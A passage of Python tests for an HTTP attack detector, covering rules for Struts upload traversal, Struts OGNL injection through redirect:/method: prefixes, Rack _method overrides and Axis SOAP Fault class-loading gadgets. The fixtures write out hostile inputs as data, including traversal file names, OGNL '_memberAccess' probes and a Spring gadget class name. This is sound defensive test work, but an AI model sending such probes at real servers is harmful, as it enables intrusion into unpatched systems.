    check("HTTP-093 does not log the value by default", "payload" not in e)
    check("HTTP-093 says attempt, not vulnerable",
          "records an attempt" in e["note"])
    check("HTTP-093 states that 6.4.0 alone does not settle it",
          "6.4.0 alone does not settle it" in e["note"])
    cfg = hw.WatchConfig(log_attack_payload=True)
    raw = _st_mp([_st_file(b"Upload"),
                  _st_field(b"UploadFileName", b"../../SECRETMARKER.jsp")])
    f2 = [x for x in _ex(raw, cfg) if x.code == "HTTP-093"][0]
    check("HTTP-093 logs the value only when asked",
          "SECRETMARKER" in f2.evidence.get("payload", ""))
    f3 = _st_find(raw, "HTTP-093")
    check("HTTP-093 withholds the value by default",
          "SECRETMARKER" not in repr(f3.evidence))
    # escalation is severity only: a plain override still fires
    f4 = _st_find(_st_mp([_st_file(b"Upload"),
                          _st_field(b"UploadContentType", b"text/plain")]),
                  "HTTP-093")
    check("HTTP-093 fires without traversal, at high",
          f4 is not None and f4.evidence["severity_class"] == "high"
          and f4.evidence["traversal"] is False)
    # absolute paths, both flavours
    for val, label in [(b"/var/lib/tomcat/x.jsp", "a unix absolute path"),
                       (b"C:\\inetpub\\x.jsp", "a windows absolute path")]:
        f5 = _st_find(_st_mp([_st_file(b"Upload"),
                              _st_field(b"UploadFileName", val)]), "HTTP-093")
        check(f"HTTP-093 flags {label}",
              f5 is not None and f5.evidence["absolute_path"] is True)


def test_http_094():
    for label, q in [
        ("the published redirect:${} PoC", b"redirect:%24%7B%231%7D=1"),
        ("action:${}", b"action:%24%7Bx%7D=1"),
        ("redirectAction:%{}", b"redirectAction:%25%7Bx%7D=1"),
        ("an opener later in the name", b"redirect:/a/b%24%7Bx%7D=1"),
    ]:
        check(f"HTTP-094 fires on {label}", "HTTP-094" in _st_codes(_st_query(q)))
    check("HTTP-094 fires in a urlencoded body",
          "HTTP-094" in _st_codes(_st_urlenc(b"redirect:%24%7Bx%7D=1")))
    check("HTTP-094 fires in a multipart field name",
          "HTTP-094" in _st_codes(_st_mp([_st_field(b"redirect:${x}")])))
    for label, q in [
        ("action:save", b"action:save=1"),
        ("redirect:/login", b"redirect:%2Flogin=1"),
        ("redirectAction:dashboard", b"redirectAction:dashboard=1"),
        ("the wrong case", b"Redirect:%24%7Bx%7D=1"),
        ("all caps", b"REDIRECT:%24%7Bx%7D=1"),
        ("a double-encoded name", b"redirect:%2524%7Bx%7D=1"),
        ("an OGNL opener in a value", b"q=%24%7Bx%7D"),
        ("a malformed escape", b"redirect:%ZZ%7Bx%7D=1"),
        ("the prefix without a colon", b"redirectx%24%7By%7D=1"),
        ("an opener but no prefix", b"foo%24%7Bx%7D=1"),
        # Struts uses startsWith, so a name that merely CONTAINS a prefix
        # is not a navigation instruction. The bite tier found that nothing
        # here covered that.
        ("a name containing but not starting with the prefix",
         b"x-redirect:%24%7By%7D=1"),
        ("a prefix embedded in a longer word", b"myaction:%24%7Bx%7D=1"),
        ("the prefix after a separator in one name",
         b"q%26redirect:%24%7By%7D=1"),
    ]:
        check(f"HTTP-094 silent on {label}",
              "HTTP-094" not in _st_codes(_st_query(q)))
    f = _st_find(_st_query(b"redirect:%24%7B%23x.getClass()%7D=1"), "HTTP-094")
    check("HTTP-094 reports the prefix", f.evidence["prefix"] == "redirect:")
    check("HTTP-094 reports the opener", f.evidence["opener"] == "${")
    check("HTTP-094 escalates on code markers",
          set(f.evidence["code_markers"]) >= {"#", "("}
          and f.evidence["severity_class"] == "critical")
    check("HTTP-094 digests the name",
          f.evidence["param_digest"].startswith("sha256:"))
    check("HTTP-094 never inspects values", "value" not in f.evidence)
    # The payload knob is off by default for every attack code. The bite
    # tier found this asserted for HTTP-093 and nowhere else, so a rule
    # that logged the name unconditionally escaped every test.
    check("HTTP-094 does not log the parameter by default",
          "payload" not in f.evidence)
    cfg094 = hw.WatchConfig(log_attack_payload=True)
    raw094 = _st_query(b"redirect:%24%7B%23x.getClass()%7D=1")
    f094 = [x for x in _ex(raw094, cfg094) if x.code == "HTTP-094"][0]
    check("HTTP-094 logs the parameter only when asked",
          "redirect:" in f094.evidence.get("payload", ""))
    g = _st_find(_st_query(b"redirect:%24%7Bx%7D=1"), "HTTP-094")
    check("HTTP-094 a bare probe stays high",
          g.evidence["severity_class"] == "high")
    check("HTTP-094 prefers the longest prefix",
          _st_find(_st_query(b"redirectAction:%24%7Bx%7D=1"),
                   "HTTP-094").evidence["prefix"] == "redirectAction:")


def test_http_095():
    for label, q in [
        ("the S2-032 PoC", b"method:%23_memberAccess=1"),
        ("method:#x", b"method:%23x=1"),
        ("method:a(b)", b"method:a(b)=1"),
        ("an empty remainder", b"method:=1"),
        ("method:@x", b"method:%40x=1"),
        ("a dotted remainder", b"method:a.b=1"),
        ("a hyphen", b"method:a-b=1"),
        ("a digit first", b"method:1abc=1"),
        ("a space inside", b"method:a+b=1"),
        ("a non-breaking space", "method:a\u00a0b=1".encode()),
        ("an Arabic-Indic digit first", "method:\u0660x=1".encode()),
    ]:
        check(f"HTTP-095 fires on {label}", "HTTP-095" in _st_codes(_st_query(q)))
    check("HTTP-095 fires in a urlencoded body",
          "HTTP-095" in _st_codes(_st_urlenc(b"method:%23x=1")))
    check("HTTP-095 fires in a multipart field name",
          "HTTP-095" in _st_codes(_st_mp([_st_field(b"method:#x")])))
    for label, q in [
        ("method:save", b"method:save=1"),
        ("method:$init", b"method:%24init=1"),
        ("method:_x1", b"method:_x1=1"),
        ("a non-ASCII method name", "method:déjà=1".encode()),
        ("a digit after the first character", b"method:a1=1"),
        ("the wrong case", b"Method:%23x=1"),
        ("a method parameter whose value holds OGNL", b"method=%23x"),
        ("a zero-width space, a valid identifier part",
         "method:a\u200bb=1".encode()),
        ("a combining mark, a valid identifier part",
         "method:a\u0301=1".encode()),
        ("an astral letter, a valid identifier start",
         "method:\U0001D49Ca=1".encode()),
        ("an Arabic-Indic digit after the first character",
         "method:x\u0660=1".encode()),
        ("a malformed escape", b"method:%ZZx=1"),
        ("a name containing but not starting with method:",
         b"xmethod:%23x=1"),
        ("method: embedded after a separator", b"a%26method:%23x=1"),
    ]:
        check(f"HTTP-095 silent on {label}",
              "HTTP-095" not in _st_codes(_st_query(q)))
    # A double-encoded payload DOES fire here, and that is not an
    # inconsistency with HTTP-094. S2-016 asks whether Struts would see an
    # OGNL opener, and after one decode %2524%7B is "%24{", which holds
    # none - so it cannot fire. S2-032 asks whether the remainder is a
    # valid Java method name, and "%23x" is not one whatever produced it.
    # No legitimate DMI client sends that, so there is no false positive to
    # trade away; a garbled or scanned attempt is still an attempt.
    check("HTTP-095 fires on a double-encoded hash, which is still not a "
          "method name", "HTTP-095" in _st_codes(_st_query(b"method:%2523x=1")))
    check("HTTP-094 stays silent on the same double-encoding, because "
          "Struts would see no opener",
          "HTTP-094" not in _st_codes(_st_query(b"redirect:%2524%7Bx%7D=1")))
    f = _st_find(_st_query(b"method:%23_memberAccess%3Dtrue=1"), "HTTP-095")
    check("HTTP-095 flags member access", f.evidence["member_access"] is True)
    check("HTTP-095 escalates to critical",
          f.evidence["severity_class"] == "critical")
    check("HTTP-095 never inspects values", "value" not in f.evidence)
    check("HTTP-095 does not log the parameter by default",
          "payload" not in f.evidence)
    cfg095 = hw.WatchConfig(log_attack_payload=True)
    f095 = [x for x in _ex(_st_query(b"method:%23_memberAccess=1"), cfg095)
            if x.code == "HTTP-095"][0]
    check("HTTP-095 logs the parameter only when asked",
          "method:" in f095.evidence.get("payload", ""))
    check("HTTP-095 marks an empty remainder",
          _st_find(_st_query(b"method:=1"), "HTTP-095")
          .evidence["empty_remainder"] is True)
    g = _st_find(_st_query(b"method:a-b=1"), "HTTP-095")
    check("HTTP-095 a non-identifier with no code marker stays high",
          g.evidence["severity_class"] == "high"
          and g.evidence["code_markers"] == [])
    # an undecodable remainder is reported as such, not silently judged
    h = _st_find(b"GET /x.action?method:\xff\xfe=1 HTTP/1.1\r\nHost: v\r\n\r\n",
                 "HTTP-095")
    check("HTTP-095 reports an undecodable remainder honestly",
          h is not None and h.evidence["undecodable"] is True)


def test_java_identifier_predicate():
    """Java's predicate, not Python's.

    str.isidentifier() disagrees in both directions: Java accepts '$' as a
    start where Python does not, and accepts U+200B as a PART where Python
    does not. Held against the JDK's own Character methods in the xcheck
    tier over every fixture code point.
    """
    I = hw.is_java_identifier
    for text, want in [
        ("save", True), ("$init", True), ("_x1", True), ("a1", True),
        ("d\u00e9j\u00e0", True), ("a\u200bb", True), ("a\u0301", True),
        ("\U0001D49Ca", True), ("x\u0660", True), ("$", True), ("_", True),
        ("", False), ("#x", False), ("a(b)", False), ("@x", False),
        ("1abc", False), ("a\u00a0b", False), ("a.b", False),
        ("a-b", False), ("a b", False), ("\u0660x", False),
        ("#_memberAccess", False),
    ]:
        check(f"java identifier: {text!r} -> {want}", I(text) == want)
    # the two places Python's own predicate differs, pinned so a future
    # refactor cannot quietly swap in str.isidentifier()
    check("java identifier: '$init' differs from Python's predicate",
          I("$init") is True and "$init".isidentifier() is False)
    check("java identifier: a zero-width space differs from Python's",
          I("a\u200bb") is True and "a\u200bb".isidentifier() is False)
    check("java identifier: start and part differ for a digit",
          hw.java_identifier_part(ord("1")) is True
          and hw.java_identifier_start(ord("1")) is False)
    check("java identifier: '$' is both start and part",
          hw.java_identifier_start(ord("$"))
          and hw.java_identifier_part(ord("$")))


def test_struts_h2c():
    """HTTP-094 and HTTP-095 read names only, so h2c costs nothing.

    HTTP-093 is absent on purpose: it needs the multipart file parts to
    know which properties Struts would have set, and DATA frames reach no
    body sink.
    """
    def drive_h2(path):
        st = hw.H2ConnectionState("h2s", synced=True)
        blk = (_hpack_literal(b":method", b"GET")
               + _hpack_literal(b":authority", b"v")
               + _hpack_literal(b":path", path))
        return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, 1, blk)],
                       from_client=True, now=1.0)
    out = drive_h2(b"/x.action?redirect:%24%7Bx%7D=1")
    check("HTTP-094 h2c: fires on a query name in :path",
          "HTTP-094" in codes(out))
    hit = [f for f in out if f.code == "HTTP-094"]
    check("HTTP-094 h2c: records the transport",
          hit and hit[0].evidence["transport"] == "h2c")
    out = drive_h2(b"/x.action?method:%23x=1")
    check("HTTP-095 h2c: fires on a query name in :path",
          "HTTP-095" in codes(out))
    out = drive_h2(b"/x.action?action:save=1&method:save=1")
    check("the Struts rules stay silent on legitimate h2c names",
          not ({"HTTP-094", "HTTP-095"} & set(codes(out))))
    out = drive_h2(b"/upload.action?top.UploadFileName=../../x.jsp")
    check("HTTP-093 does not fire over h2c, having no file parts",
          "HTTP-093" not in codes(out))


def test_struts_registry():
    for code, tier, cves in [
        ("HTTP-093", "F", {"CVE-2024-53677", "CVE-2023-50164"}),
        ("HTTP-094", "F", {"CVE-2013-2251"}),
        ("HTTP-095", "F", {"CVE-2016-3081"}),
    ]:
        d = hw.FINDING_REGISTRY[code]
        check(f"{code} is tier {tier}", d.tier == tier)
        check(f"{code} carries its CVEs", set(d.cves) == cves)
        check(f"{code} is exact-confidence", d.confidence == "exact")
    check("HTTP-095 is registered high, matching its 8.1 score",
          hw.FINDING_REGISTRY["HTTP-095"].severity == "high")
    check("S2-016 is recorded as KEV with its date",
          hw.CVE_CATALOG["CVE-2013-2251"]["kev_added"] == "2022-03-25")
    check("S2-032 is recorded as KEV with its date",
          hw.CVE_CATALOG["CVE-2016-3081"]["kev_added"] == "2026-10-08")
    check("neither upload CVE is claimed as KEV",
          hw.CVE_CATALOG["CVE-2024-53677"]["kev"] is False
          and hw.CVE_CATALOG["CVE-2023-50164"]["kev"] is False)
    for cve in ("CVE-2013-2248", "CVE-2016-3087", "CVE-2016-4438"):
        check(f"{cve} is recorded as deferred", cve in hw.DEFERRED_CVES)


# ---------------------------------------------------------------------------
# HTTP-096: Rack::MethodOverride _method grammar (Ruby2Shell)
# ---------------------------------------------------------------------------
DF = b"\xDF"
_TP = b"text/plain; charset="


def _rb_mp(parts, boundary=b"----rb", method=b"POST", target=b"/users/1"):
    body = b""
    for h, v in parts:
        body += b"--" + boundary + b"\r\n" + h + b"\r\n\r\n" + v + b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    return (method + b" " + target + b" HTTP/1.1\r\nHost: rails\r\n"
            b"Content-Type: multipart/form-data; boundary=" + boundary
            + b"\r\nContent-Length: " + str(len(body)).encode()
            + b"\r\n\r\n" + body)


def _rb_field(name, val, ctype=None):
    h = b'Content-Disposition: form-data; name="' + name + b'"'
    if ctype:
        h += b"\r\nContent-Type: " + ctype
    return (h, val)


def _rb_file(name, val, ctype=b"text/plain; charset=ISO-8859-1"):
    return (b'Content-Disposition: form-data; name="' + name
            + b'"; filename="f.txt"\r\nContent-Type: ' + ctype, val)


def _rb_urlenc(body, method=b"POST",
               ctype=b"application/x-www-form-urlencoded"):
    return (method + b" /users/1 HTTP/1.1\r\nHost: rails\r\nContent-Type: "
            + ctype + b"\r\nContent-Length: " + str(len(body)).encode()
            + b"\r\n\r\n" + body)


def _f096(raw):
    for f in _ex(raw):
        if f.code == "HTTP-096":
            return f
    return None


def test_096_method_token_grammar():
    """The token set is RFC 9110 5.6.2, not ASCII letters."""
    V = hw.method_token_violations
    check("096 grammar: a plain method is clean", V(b"PUT") == [])
    check("096 grammar: lower case is still a token", V(b"delete") == [])
    for m in (b"M-SEARCH", b"PROPFIND", b"X-MS-ENUMATTS", b"PATCH",
              b"!#$%&'*+-.^_|~`", b"MKCALENDAR", b"VERSION-CONTROL"):
        check(f"096 grammar: {m.decode()} is a legitimate method token",
              V(m) == [])
    check("096 grammar: a space is not a tchar", V(b"PU T") == [0x20])
    check("096 grammar: a control byte is not a tchar", V(b"PUT\x01") == [1])
    check("096 grammar: 0xDF is not a tchar", V(DF) == [0xDF])
    check("096 grammar: violations are reported sorted and deduplicated",
          V(b"A B\x01B ") == [0x01, 0x20])
    # the separators RFC 9110 excludes from a token
    for bad in b'"(),/:;<=>?@[\\]{}':
        check(f"096 grammar: {chr(bad)!r} is excluded from a token",
              V(bytes((bad,))) == [bad])


def test_096_growing_encodings_are_the_measured_set():
    """Only the 14 encodings whose upcase of 0xDF grows may escalate."""
    canon = set(hw.RUBY_GROWING_ENCODINGS.values())
    check("096 encodings: exactly 14 canonical names", len(canon) == 14)
    for n in (1, 2, 3, 4, 9, 10, 13, 14, 15, 16):
        check(f"096 encodings: ISO-8859-{n} grows",
              ("ISO-8859-%d" % n).encode() in canon)
    for n in (1250, 1252, 1254, 1257):
        check(f"096 encodings: Windows-{n} grows",
              ("Windows-%d" % n).encode() in canon)
    # The advisory's generic "ISO-8859-x and Windows-125x" is over-broad.
    # In these the byte 0xDF is not sharp s and the conversion is flat, so
    # escalating on them would be a false positive.
    for label in (b"iso-8859-5", b"iso-8859-6", b"iso-8859-7", b"iso-8859-8",
                  b"iso-8859-11", b"windows-1251", b"windows-1253",
                  b"windows-1255", b"windows-1256", b"windows-1258",
                  b"utf-8", b"us-ascii", b"koi8-r", b"shift_jis"):
        check(f"096 encodings: {label.decode()} must NOT escalate",
              label not in hw.RUBY_GROWING_ENCODINGS)
    check("096 encodings: every alias Ruby accepts is present",
          len(hw.RUBY_GROWING_ENCODINGS) == 28)
    check("096 encodings: the ISO8859-N alias form resolves",
          hw.RUBY_GROWING_ENCODINGS.get(b"iso8859-15") == b"ISO-8859-15")
    check("096 encodings: the CPNNNN alias form resolves",
          hw.RUBY_GROWING_ENCODINGS.get(b"cp1252") == b"Windows-1252")
    check("096 encodings: 'latin1' is absent, as Ruby rejects it",
          b"latin1" not in hw.RUBY_GROWING_ENCODINGS)
    check("096 encodings: the growing byte is 0xDF", hw.RUBY_GROWING_BYTE == 0xDF)


def test_096_rack_part_encoding_parity():
    """rack_part_encoding against every Rack 2.2.7 measurement."""
    def enc(ct, name=b"_method", filename=False):
        disp = b'form-data; name="' + name + b'"'
        if filename:
            disp += b'; filename="f.txt"'
        body = (b"--b\r\nContent-Disposition: " + disp + b"\r\nContent-Type: "
                + ct + b"\r\n\r\n" + DF + b"\r\n--b--\r\n")
        parts, _ = hw.parse_multipart(body, b"b")
        return hw.rack_part_encoding(parts[0])
    cases = [
        (b"text/plain; charset=ISO-8859-1", b"ISO-8859-1"),
        (b"text/plain;charset=ISO-8859-1", b"ISO-8859-1"),
        (b"text/plain\t; charset=ISO-8859-1", b"ISO-8859-1"),
        (b'text/plain; charset="ISO-8859-1"; y=2', b"ISO-8859-1"),
        (b"text/plain; x=1; charset=ISO-8859-1", b"ISO-8859-1"),
        (b"text/plain; charset=CP1252", b"Windows-1252"),
        # media type is compared case-SENSITIVELY, measured
        (b"TEXT/PLAIN; charset=ISO-8859-1", None),
        (b"Text/Plain; charset=ISO-8859-1", None),
        # so is the parameter name, measured
        (b"text/plain; CHARSET=ISO-8859-1", None),
        (b"text/plain; Charset=ISO-8859-1", None),
        # a label Ruby cannot resolve raises out of the parser: the request
        # 500s and never reaches the application
        (b"text/plain; charset=ISO-8859-1extra", None),
        (b"text/plain; charset=", None),
        # a charset on anything but text/plain is not honoured
        (b"application/octet-stream; charset=ISO-8859-1", None),
        (b"text/html; charset=ISO-8859-1", None),
        # flat encodings cannot reach the overflow
        (b"text/plain; charset=ISO-8859-7", None),
        (b"text/plain; charset=Windows-1251", None),
    ]
    for ct, want in cases:
        check(f"096 parity: {ct.decode()!r} -> {want}", enc(ct) == want)
    check("096 parity: a part with a filename is never tagged",
          enc(b"text/plain; charset=ISO-8859-1", filename=True) is None)
    check("096 parity: a part with no Content-Type is not tagged",
          hw.rack_part_encoding(hw.parse_multipart(
              b'--b\r\nContent-Disposition: form-data; name="_method"'
              b"\r\n\r\n" + DF + b"\r\n--b--\r\n", b"b")[0][0]) is None)


def test_096_escalates_only_with_a_growing_encoding():
    f = _f096(_rb_mp([_rb_field(b"_method", DF * 21,
                                _TP + b"ISO-8859-1")]))
    check("096: ISO-8859-1 part with 21 x 0xDF is critical",
          f is not None and f.severity == "critical")
    check("096: the growing byte is counted",
          f is not None and f.evidence["growing_byte_count"] == 21)
    check("096: the tagged encoding is reported canonically",
          f is not None and f.evidence["tagged_encoding"] == "ISO-8859-1")
    check("096: the declared charset is reported",
          f is not None and f.evidence["declared_charset"] == "ISO-8859-1")
    check("096: the raw value never appears in evidence by default",
          f is not None and "payload" not in f.evidence)
    check("096: the value is reported by digest and length only",
          f is not None and f.evidence["value_digest"].startswith("sha256:")
          and f.evidence["value_length"] == 21)
    f = _f096(_rb_mp([_rb_field(b"_method", DF * 21,
                                _TP + b"windows-1252")]))
    check("096: Windows-1252 escalates too",
          f is not None and f.severity == "critical"
          and f.evidence["tagged_encoding"] == "Windows-1252")
    f = _f096(_rb_mp([_rb_field(b"_method", DF * 40,
                                _TP + b"ISO-8859-15")]))
    check("096: escalation does not depend on the published count of 21",
          f is not None and f.severity == "critical"
          and f.evidence["growing_byte_count"] == 40)
    f = _f096(_rb_mp([_rb_field(b"_method", DF, _TP + b"ISO-8859-1")]))
    check("096: a single 0xDF under a growing encoding still escalates",
          f is not None and f.severity == "critical")
    # the flat encodings
    f = _f096(_rb_mp([_rb_field(b"_method", DF * 21, _TP + b"ISO-8859-7")]))
    check("096: a flat legacy encoding fires base, not critical",
          f is not None and f.severity == "warn"
          and f.evidence["tagged_encoding"] is None)
    # a growing encoding without the byte
    f = _f096(_rb_mp([_rb_field(b"_method", b"PU T", _TP + b"ISO-8859-1")]))
    check("096: a growing encoding with no 0xDF fires base",
          f is not None and f.severity == "warn"
          and f.evidence["growing_byte_count"] == 0)


def test_096_charset_field_is_not_a_rack_carrier():
    """_charset_ does not exist in Rack, so it cannot escalate.

    The advisory treats a preceding _charset_ field as a way to tag the
    value. Measured against rack 2.2.7 it is not: the string "_charset_"
    appears nowhere in the gem, and both a preceding and a following
    _charset_ field left the value UTF-8. It is an ActionDispatch feature,
    not a Rack one, so escalating on it would be a false positive.
    """
    f = _f096(_rb_mp([_rb_field(b"_charset_", b"ISO-8859-1"),
                      _rb_field(b"_method", DF * 21)]))
    check("096 _charset_: still fires, because the field is malformed",
          f is not None and f.severity == "warn")
    check("096 _charset_: but does NOT escalate",
          f is not None and f.evidence["tagged_encoding"] is None)
    f = _f096(_rb_mp([_rb_field(b"_method", DF * 21),
                      _rb_field(b"_charset_", b"ISO-8859-1")]))
    check("096 _charset_: a following field does not escalate either",
          f is not None and f.severity == "warn")


def test_096_urlencoded_carrier_cannot_escalate():
    """A urlencoded body is never legacy-tagged, measured."""
    f = _f096(_rb_urlenc(b"_method=" + b"%DF" * 21))
    check("096 urlencoded: fires on the decoded bytes",
          f is not None and f.evidence["carrier"] == "urlencoded"
          and f.evidence["growing_byte_count"] == 21)
    check("096 urlencoded: base severity only",
          f is not None and f.severity == "warn")
    f = _f096(_rb_urlenc(
        b"_method=%DF",
        ctype=b"application/x-www-form-urlencoded; charset=ISO-8859-1"))
    check("096 urlencoded: a request charset does not tag the value",
          f is not None and f.severity == "warn"
          and f.evidence["tagged_encoding"] is None)
    check("096 urlencoded: the declared charset is still reported",
          f is not None and f.evidence["declared_charset"] == "ISO-8859-1")
    check("096 urlencoded: the value is percent-decoded once",
          _f096(_rb_urlenc(b"_method=%2520")) is None)


def test_096_post_gate_and_excluded_carriers():
    """ALLOWED_METHODS is %w[POST]; the query string and the header are out."""
    for m in (b"GET", b"PUT", b"DELETE", b"PATCH", b"HEAD", b"OPTIONS"):
        check(f"096 gate: {m.decode()} does not reach the middleware",
              _f096(_rb_mp([_rb_field(b"_method", DF * 21,
                                      _TP + b"ISO-8859-1")],
                           method=m)) is None)
    check("096 gate: POST does",
          _f096(_rb_mp([_rb_field(b"_method", DF * 21,
                                  _TP + b"ISO-8859-1")])) is not None)
    check("096 carriers: the query string is not read",
          _f096(b"POST /u?_method=" + b"%DF" * 21
                + b" HTTP/1.1\r\nHost: r\r\n\r\n") is None)
    check("096 carriers: X-HTTP-Method-Override is excluded",
          _f096(b"POST /u HTTP/1.1\r\nHost: r\r\n"
                b"X-HTTP-Method-Override: PU\xDFT\r\n\r\n") is None)
    check("096 carriers: a malformed override header is still excluded",
          _f096(b"POST /u HTTP/1.1\r\nHost: r\r\n"
                b"X-HTTP-Method-Override: \x01\xDF \r\n\r\n") is None)
    check("096 carriers: _method as a file part is not read",
          _f096(_rb_mp([_rb_file(b"_method", DF * 21)])) is None)


def test_096_negatives():
    for m in (b"PATCH", b"delete", b"put", b"POST", b"M-SEARCH"):
        check(f"096 negative: multipart _method={m.decode()} is silent",
              _f096(_rb_mp([_rb_field(b"_method", m,
                                      _TP + b"ISO-8859-1")])) is None)
        check(f"096 negative: urlencoded _method={m.decode()} is silent",
              _f096(_rb_urlenc(b"_method=" + m)) is None)
    check("096 negative: a legacy part named comment full of 0xDF is silent",
          _f096(_rb_mp([_rb_field(b"comment", DF * 21,
                                  _TP + b"ISO-8859-1")])) is None)
    check("096 negative: a UTF-8 sharp s in another field is silent",
          _f096(_rb_mp([_rb_field(b"note", "ß".encode(),
                                  _TP + b"ISO-8859-1")])) is None)
    check("096 negative: no _method at all is silent",
          _f096(_rb_mp([_rb_field(b"title", b"x")])) is None)
    check("096 negative: an empty _method is silent",
          _f096(_rb_mp([_rb_field(b"_method", b"")])) is None)


def test_096_duplicate_fields_are_last_wins():
    """Measured: both carriers keep the LAST _method."""
    check("096 duplicates: multipart last-wins, clean last value is silent",
          _f096(_rb_mp([_rb_field(b"_method", DF, _TP + b"ISO-8859-1"),
                        _rb_field(b"_method", b"PUT",
                                  _TP + b"ISO-8859-1")])) is None)
    f = _f096(_rb_mp([_rb_field(b"_method", b"PUT", _TP + b"ISO-8859-1"),
                      _rb_field(b"_method", DF, _TP + b"ISO-8859-1")]))
    check("096 duplicates: multipart last-wins, hostile last value fires",
          f is not None and f.severity == "critical")
    check("096 duplicates: urlencoded last-wins, clean last value is silent",
          _f096(_rb_urlenc(b"_method=%DF&_method=PUT")) is None)
    check("096 duplicates: urlencoded last-wins, hostile last value fires",
          _f096(_rb_urlenc(b"_method=PUT&_method=%DF")) is not None)


def test_096_payload_logging_is_off_by_default():
    raw = _rb_mp([_rb_field(b"_method", DF * 21, _TP + b"ISO-8859-1")])
    f = _f096(raw)
    check("096 payload: absent by default", f is not None
          and "payload" not in f.evidence)
    cfg = hw.WatchConfig(log_attack_payload=True)
    hit = [x for x in _ex(raw, cfg) if x.code == "HTTP-096"]
    check("096 payload: present only when the operator turns it on",
          hit and "payload" in hit[0].evidence)


# ---------------------------------------------------------------------------
# HTTP-097 / HTTP-098: inbound SOAP Fault and DOCTYPE (Axis 1.x)
# ---------------------------------------------------------------------------
_E11 = "http://schemas.xmlsoap.org/soap/envelope/"
_E12 = "http://www.w3.org/2003/05/soap-envelope"
_GADGET = "org.springframework.context.support.ClassPathXmlApplicationContext"


def _sx_req(xml, ctype=b"text/xml; charset=utf-8", method=b"POST",
            target=b"/dms/services/ServerUI"):
    if isinstance(xml, str):
        xml = xml.encode()
    return (method + b" " + target + b" HTTP/1.1\r\nHost: nc.corp\r\n"
            b"Content-Type: " + ctype + b"\r\nContent-Length: "
            + str(len(xml)).encode() + b"\r\n\r\n" + xml)


def _sx_env11(inner, decl='<?xml version="1.0"?>'):
    return (f'{decl}<s:Envelope xmlns:s="{_E11}"><s:Body>{inner}'
            f'</s:Body></s:Envelope>')


def _sx_fault(detail=None, cls=None):
    d = detail if detail is not None else \
        f'<detail><exceptionName>{cls or _GADGET}</exceptionName></detail>'
    return f'<s:Fault><faultcode>s:Server</faultcode>' \
           f'<faultstring>x</faultstring>{d}</s:Fault>'


def _f(raw, code):
    for f in _ex(raw):
        if f.code == code:
            return f
    return None


def test_097_axis_containment_chain_is_measured():
    """soap_fault_exception_names against every Axis 1.4 measurement.

    Each case below was run through the real jar with a recording class
    loader; "fires" means Axis asked its class loader for the name.
    """
    S = hw.soap_fault_exception_names
    hit = lambda x: bool(S(x))
    # fires
    check("097 chain: SOAP 1.1 detail/exceptionName",
          hit(_sx_env11(_sx_fault())))
    check("097 chain: a foreign prefix on exceptionName still fires",
          hit(_sx_env11(_sx_fault(
              '<detail xmlns:ax="urn:other">'
              '<ax:exceptionName>a.B</ax:exceptionName></detail>'))))
    check("097 chain: a default namespace on exceptionName still fires",
          hit(_sx_env11(_sx_fault(
              '<detail><exceptionName xmlns="urn:z">a.B</exceptionName>'
              '</detail>'))))
    check("097 chain: a namespace-qualified SOAP 1.1 detail fires",
          hit(_sx_env11(_sx_fault(
              '<s:detail><exceptionName>a.B</exceptionName></s:detail>'))))
    check("097 chain: a Fault that is not the first Body child fires",
          hit(_sx_env11('<ns:ping xmlns:ns="urn:x"/>' + _sx_fault())))
    check("097 chain: SOAP 1.2 Detail fires",
          hit(f'<env:Envelope xmlns:env="{_E12}"><env:Body><env:Fault>'
              f'<env:Code><env:Value>env:Receiver</env:Value></env:Code>'
              f'<env:Detail><exceptionName>a.B</exceptionName></env:Detail>'
              f'</env:Fault></env:Body></env:Envelope>'))
    # does not fire - each one measured NOT to reach the class loader
    check("097 chain: ExceptionName is case-sensitive",
          not hit(_sx_env11(_sx_fault(
              '<detail><ExceptionName>a.B</ExceptionName></detail>'))))
    check("097 chain: a capital Detail does not work in SOAP 1.1",
          not hit(_sx_env11(_sx_fault(
              '<Detail><exceptionName>a.B</exceptionName></Detail>'))))
    check("097 chain: exceptionName outside detail does not fire",
          not hit(_sx_env11(_sx_fault(
              '<exceptionName>a.B</exceptionName>'))))
    check("097 chain: exceptionName nested deeper than detail does not fire",
          not hit(_sx_env11(_sx_fault(
              '<detail><wrap><exceptionName>a.B</exceptionName></wrap>'
              '</detail>'))))
    check("097 chain: detail nested deeper than Fault does not fire",
          not hit(_sx_env11(
              '<s:Fault><faultcode>a</faultcode><mid><detail>'
              '<exceptionName>a.B</exceptionName></detail></mid></s:Fault>')))
    check("097 chain: a Fault nested deeper than Body does not fire",
          not hit(_sx_env11('<wrap>' + _sx_fault() + '</wrap>')))
    check("097 chain: a Fault with no namespace does not fire",
          not hit(_sx_env11(
              '<Fault><faultcode>a</faultcode><detail>'
              '<exceptionName>a.B</exceptionName></detail></Fault>')))
    check("097 chain: a foreign-namespace Fault does not fire",
          not hit(_sx_env11(
              '<f:Fault xmlns:f="urn:bogus"><faultcode>a</faultcode><detail>'
              '<exceptionName>a.B</exceptionName></detail></f:Fault>')))
    check("097 chain: a lower-case fault does not fire",
          not hit(_sx_env11(
              '<s:fault><faultcode>a</faultcode><detail>'
              '<exceptionName>a.B</exceptionName></detail></s:fault>')))
    check("097 chain: a lower-case SOAP 1.2 detail does not fire",
          not hit(f'<env:Envelope xmlns:env="{_E12}"><env:Body><env:Fault>'
                  f'<env:detail><exceptionName>a.B</exceptionName>'
                  f'</env:detail></env:Fault></env:Body></env:Envelope>'))
    check("097 chain: an unqualified SOAP 1.2 Detail does not fire",
          not hit(f'<env:Envelope xmlns:env="{_E12}"><env:Body><env:Fault>'
                  f'<Detail><exceptionName>a.B</exceptionName>'
                  f'</Detail></env:Fault></env:Body></env:Envelope>'))
    check("097 chain: a non-SOAP envelope namespace does not fire",
          not hit('<s:Envelope xmlns:s="urn:nope"><s:Body>'
                  + _sx_fault() + '</s:Body></s:Envelope>'))


def test_097_reference_indirection_is_not_followed():
    """Axis was measured NOT to resolve a multiRef/href on exceptionName."""
    S = hw.soap_fault_exception_names
    check("097 href: an href indirection does not fire",
          not S(_sx_env11(_sx_fault(
              '<detail><exceptionName href="#id0"/></detail>'))))
    check("097 href: an empty exceptionName does not fire",
          not S(_sx_env11(_sx_fault(
              '<detail><exceptionName/></detail>'))))
    check("097 href: a multiRef elsewhere in the body does not fire",
          not S(_sx_env11(
              _sx_fault('<detail><exceptionName href="#id0"/></detail>')
              + '<multiRef id="id0">a.B</multiRef>')))


def test_097_text_forms_resolve_like_axis():
